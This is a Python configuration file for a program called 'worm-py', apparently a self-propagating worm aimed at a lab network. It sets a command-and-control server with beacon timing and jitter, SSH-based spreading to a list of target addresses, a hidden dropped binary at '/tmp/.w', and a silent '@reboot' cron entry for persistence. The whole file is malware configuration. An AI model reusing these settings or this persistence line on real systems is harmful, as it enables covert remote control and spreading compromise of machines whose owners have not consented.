# config.py — worm-py
C2_HOST       = "172.26.255.151"
C2_PORT       = 443
C2_JITTER_PCT = 30
C2_SLEEP_SEC  = 60

LAB_IFACE    = "eth0"
LAB_GATEWAY  = "192.168.181.1"
LAB_TARGETS = ["192.168.181.128","192.168.181.131", "192.168.181.134", "192.168.181.133"]
LAB_SCAN_BLIND = False

SSH_PORT         = 22
SCAN_TIMEOUT_MS  = 500
SPREAD_RETRY_MAX = 3
SPREAD_DEDUP_MAX = 512
WORM_PATH        = "/tmp/.w"
CRON_ENTRY       = "@reboot /tmp/.w >/dev/null 2>&1"